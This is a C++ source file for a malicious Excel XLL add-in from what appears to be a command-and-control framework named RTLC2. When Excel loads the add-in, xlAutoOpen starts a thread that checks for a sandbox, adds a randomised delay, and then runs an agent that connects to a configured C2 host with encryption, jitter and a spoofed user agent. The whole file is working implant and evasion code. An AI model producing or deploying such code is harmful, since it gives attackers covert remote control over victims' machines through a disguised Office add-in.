#ifdef _WIN32
#include <windows.h>
#include "config.h"
#include "agent.h"
#include "evasion.h"
#include <cstdlib>

static volatile LONG g_started = 0;

static void StartAgent() {
    if (InterlockedCompareExchange(&g_started, 1, 0) != 0)
        return;

#if RTLC2_SANDBOX_EVASION
    if (rtlc2::evasion::IsSandbox())
        return;
#endif

    rtlc2::AgentConfig config;
    config.c2_host        = RTLC2_C2_HOST;
    config.c2_port        = RTLC2_C2_PORT;
    config.use_tls        = RTLC2_USE_TLS;
    config.sleep_interval = RTLC2_SLEEP_SEC;
    config.jitter         = RTLC2_JITTER_PCT;
    config.aes_key        = RTLC2_AES_KEY_HEX;
    config.user_agent     = RTLC2_USER_AGENT;

    rtlc2::Agent agent(config);
    agent.Run();
}

static DWORD WINAPI AgentThread(LPVOID lpParam) {
    (void)lpParam;

#if RTLC2_DELAY_EXEC
    // Short async delay - safe in background thread, not DllMain
    Sleep(2000 + (GetTickCount() % 3000));
#endif

    StartAgent();
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    (void)lpvReserved;

    if (fdwReason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hinstDLL);
    }
    return TRUE;
}

// Called by Excel when the add-in is loaded
extern "C" __declspec(dllexport) int WINAPI xlAutoOpen(void) {
    CreateThread(NULL, 0, AgentThread, NULL, 0, NULL);
    return 1;
}

// Called by Excel when the add-in is about to be unloaded
extern "C" __declspec(dllexport) int WINAPI xlAutoClose(void) {
    return 1;
}

// Called by Excel when user activates add-in via Add-Ins dialog
extern "C" __declspec(dllexport) int WINAPI xlAutoAdd(void) {
    return 1;
}

// Called by Excel when user deactivates add-in via Add-Ins dialog
extern "C" __declspec(dllexport) int WINAPI xlAutoRemove(void) {
    return 1;
}

#endif // _WIN32
